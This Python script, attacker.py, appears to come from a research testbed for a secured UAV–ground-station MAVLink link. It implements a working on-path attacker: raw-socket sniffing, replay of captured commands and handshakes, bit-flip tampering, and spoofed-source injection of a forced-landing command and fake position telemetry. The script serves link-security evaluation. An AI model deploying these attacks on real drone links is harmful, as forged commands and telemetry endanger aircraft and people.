#!/usr/bin/env python3
"""attacker.py - on-path radio attacker for the UAV<->GCS link (runs inside a link namespace).

Run inside the GCS-side namespace (sees/injects on g<i>) with nsenter. Capabilities (Dolev-Yao on the
radio hop): passive capture of every datagram, injection of arbitrary datagrams with spoofed source
addresses/ports. No access to keys.

Scenario (times relative to start):
  sniff     whole run: capture datagrams; count MAVLink frames recoverable from payloads (eavesdropping)
  replay    at --t-replay: re-inject every captured GCS->UAV data datagram (commands, heartbeats...)
  tamper    at --t-tamper: re-inject captured GCS->UAV data datagrams with one payload byte flipped
  inject    at --t-inject: forge MAVLink COMMAND_LONG(MAV_CMD_NAV_LAND) "from the GCS" (5/s for 10 s) and
            forged GLOBAL_POSITION_INT "from the UAV" towards the GCS (telemetry spoofing)
  hsreplay  at --t-hsreplay: replay captured handshake requests (M1/R1) to the GCS

Every injected datagram is wrapped in the link format of the mode under test:
  plain 0x20|mavlink   mavsign 0x21|linkid|ts48|mavlink|tag6   pq 0x04|seq64|ct|tag16
The attacker has no key, so authenticated formats carry random tags.

Writes <out>_attack.json with counts; the effect is measured at the endpoints (pqlink counters, PX4
flight-mode changes seen by the GCS app).
"""
import argparse
import json
import os
import random
import socket
import struct
import threading
import time

os.environ.setdefault("MAVLINK20", "1")
from pymavlink.dialects.v20 import common as mavlink2  # noqa: E402

ETH_P_IP = 0x0800
ETH_P_ALL = 0x0003  # needed to see outgoing frames too (ETH_P_IP taps only get incoming ones)


def csum(b):
    if len(b) % 2:
        b += b"\0"
    s = sum(struct.unpack(f"!{len(b) // 2}H", b))
    s = (s >> 16) + (s & 0xFFFF)
    s += s >> 16
    return (~s) & 0xFFFF


def udp_packet(src, sport, dst, dport, payload):
    ulen = 8 + len(payload)
    pseudo = socket.inet_aton(src) + socket.inet_aton(dst) + struct.pack("!BBH", 0, 17, ulen)
    uh = struct.pack("!HHHH", sport, dport, ulen, 0)
    c = csum(pseudo + uh + payload) or 0xFFFF
    uh = struct.pack("!HHHH", sport, dport, ulen, c)
    tot = 20 + ulen
    ih = struct.pack("!BBHHHBBH4s4s", 0x45, 0, tot, random.randint(0, 65535), 0, 64, 17, 0, socket.inet_aton(src),
                     socket.inet_aton(dst))
    ih = ih[:10] + struct.pack("!H", csum(ih)) + ih[12:]
    return ih + uh + payload


class Attacker:
    def __init__(self, a):
        self.a = a
        self.rx = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(ETH_P_ALL))
        self.rx.bind((a.iface, 0))
        self.rx.settimeout(0.2)
        self.tx = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
        self.down = []  # captured GCS->UAV data datagrams (src, sport, dst, dport, payload)
        self.hs = []  # captured UAV->GCS handshake requests
        self.uav_port = None
        self.stats = dict(captured=0, captured_down_data=0, captured_hs=0, eavesdropped_mavlink_frames=0,
                          eavesdropped_by_type={}, replay_sent=0, tamper_sent=0, inject_cmd_sent=0,
                          inject_tlm_sent=0, hsreplay_sent=0)
        self.mav = mavlink2.MAVLink(None, srcSystem=255, srcComponent=190)
        self.parser = mavlink2.MAVLink(None)
        self.parser.robust_parsing = True
        self.stop = threading.Event()
        self.t0 = time.time()

    def parse_mavlink(self, b):
        try:
            msgs = self.parser.parse_buffer(b) or []
        except Exception:
            msgs = []
        for m in msgs:
            if m.get_type() == "BAD_DATA":
                continue
            self.stats["eavesdropped_mavlink_frames"] += 1
            t = m.get_type()
            d = self.stats["eavesdropped_by_type"]
            d[t] = d.get(t, 0) + 1

    def sniff(self):
        gip, uip = self.a.gcs_ip, self.a.uav_ip
        while not self.stop.is_set():
            try:
                f = self.rx.recv(65535)
            except socket.timeout:
                continue
            if f[12:14] != b"\x08\x00":
                continue
            ip = f[14:]
            if len(ip) < 28 or ip[9] != 17:
                continue
            ihl = (ip[0] & 15) * 4
            flags_off = struct.unpack("!H", ip[6:8])[0]
            if flags_off & 0x3FFF:  # IP fragments (large handshake messages): skip in this simple sniffer
                continue
            src, dst = socket.inet_ntoa(ip[12:16]), socket.inet_ntoa(ip[16:20])
            sport, dport = struct.unpack("!HH", ip[ihl:ihl + 4])
            p = ip[ihl + 8:]
            if not p:
                continue
            self.stats["captured"] += 1
            if src == gip and dst == uip:
                self.uav_port = dport
                if p[0] in (0x04, 0x20, 0x21):
                    self.down.append((src, sport, dst, dport, p))
                    self.stats["captured_down_data"] += 1
            elif src == uip and dst == gip:
                self.uav_port = sport
                if p[0] in (0x01, 0x05):
                    self.hs.append((src, sport, dst, dport, p))
                    self.stats["captured_hs"] += 1
                    if self.a.fast_hsreplay:  # replay inside the freshness window (~300 ms later)
                        threading.Timer(0.3, self._fast_replay, args=((src, sport, dst, dport, p),)).start()
            # eavesdropping: what an observer recovers from the payload
            body = {0x20: p[1:], 0x21: p[8:-6] if len(p) > 14 else b""}.get(p[0])
            if body:
                self.parse_mavlink(body)

    def send(self, src, sport, dst, dport, payload):
        self.tx.sendto(udp_packet(src, sport, dst, dport, payload), (dst, 0))

    def wrap(self, mav_bytes):
        m = self.a.mode
        if m == "plain":
            return b"\x20" + mav_bytes
        if m == "mavsign":
            ts = int((time.time() - 1420070400) * 1e5) & ((1 << 48) - 1)
            return b"\x21" + bytes([0]) + ts.to_bytes(6, "little") + mav_bytes + os.urandom(6)
        return b"\x04" + random.getrandbits(40).to_bytes(8, "big") + os.urandom(len(mav_bytes)) + os.urandom(16)

    def at(self, t):
        while not self.stop.is_set() and time.time() - self.t0 < t:
            time.sleep(0.05)
        return not self.stop.is_set()

    def run(self):
        a = self.a
        threading.Thread(target=self.sniff, daemon=True).start()
        steps = sorted([(a.t_replay, "replay"), (a.t_tamper, "tamper"), (a.t_inject, "inject"),
                        (a.t_hsreplay, "hsreplay")])
        for t, what in steps:
            if t < 0 or not self.at(t):
                continue
            getattr(self, "do_" + what)()
        self.at(a.duration)
        self.stop.set()
        self.stats["uav_port"] = self.uav_port
        json.dump(self.stats, open(a.out + "_attack.json", "w"), indent=1)

    def do_replay(self):
        for (s, sp, d, dp, p) in list(self.down):
            self.send(s, sp, d, dp, p)
            self.stats["replay_sent"] += 1
            time.sleep(0.002)

    def do_tamper(self):
        for (s, sp, d, dp, p) in list(self.down)[-300:]:
            q = bytearray(p)
            k = random.randrange(9 if p[0] == 0x04 else 1, len(q))
            q[k] ^= 1 << random.randrange(8)
            self.send(s, sp, d, dp, bytes(q))
            self.stats["tamper_sent"] += 1
            time.sleep(0.002)

    def do_inject(self):
        if self.uav_port is None:
            return
        end = time.time() + 10
        lat, lon = 473977000, 85461000
        while time.time() < end and not self.stop.is_set():
            # forged command towards the vehicle (spoofing the GCS)
            cmd = self.mav.command_long_encode(self.a.target_sys, 1, 21, 0, 0, 0, 0, 0, 0, 0, 0)  # NAV_LAND
            self.send(self.a.gcs_ip, 5000, self.a.uav_ip, self.uav_port, self.wrap(cmd.pack(self.mav)))
            self.stats["inject_cmd_sent"] += 1
            # forged telemetry towards the GCS (spoofing the vehicle)
            fake = mavlink2.MAVLink(None, srcSystem=self.a.target_sys, srcComponent=1)
            pos = fake.global_position_int_encode(int(time.time() * 1000) & 0xFFFFFFFF, lat, lon, 500000, 480000,
                                                  0, 0, 0, 0)
            self.send(self.a.uav_ip, self.uav_port, self.a.gcs_ip, 5000, self.wrap(pos.pack(fake)))
            self.stats["inject_tlm_sent"] += 1
            time.sleep(0.2)

    def _fast_replay(self, pkt):
        if not self.stop.is_set():
            self.send(*pkt)
            self.stats["hsreplay_fast_sent"] = self.stats.get("hsreplay_fast_sent", 0) + 1

    def do_hsreplay(self):
        for (s, sp, d, dp, p) in list(self.hs)[-5:]:
            self.send(s, sp, d, dp, p)
            self.stats["hsreplay_sent"] += 1
            time.sleep(0.2)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--iface", required=True)
    ap.add_argument("--gcs-ip", required=True)
    ap.add_argument("--uav-ip", required=True)
    ap.add_argument("--mode", choices=["plain", "mavsign", "pq"], required=True)
    ap.add_argument("--target-sys", type=int, default=1)
    ap.add_argument("--t-replay", type=float, default=-1)
    ap.add_argument("--t-tamper", type=float, default=-1)
    ap.add_argument("--t-inject", type=float, default=-1)
    ap.add_argument("--t-hsreplay", type=float, default=-1)
    ap.add_argument("--duration", type=float, default=600)
    ap.add_argument("--fast-hsreplay", type=int, default=1)
    ap.add_argument("--out", required=True)
    a = ap.parse_args()
    import signal
    att = Attacker(a)
    signal.signal(signal.SIGTERM, lambda *x: att.stop.set())
    att.run()


if __name__ == "__main__":
    main()
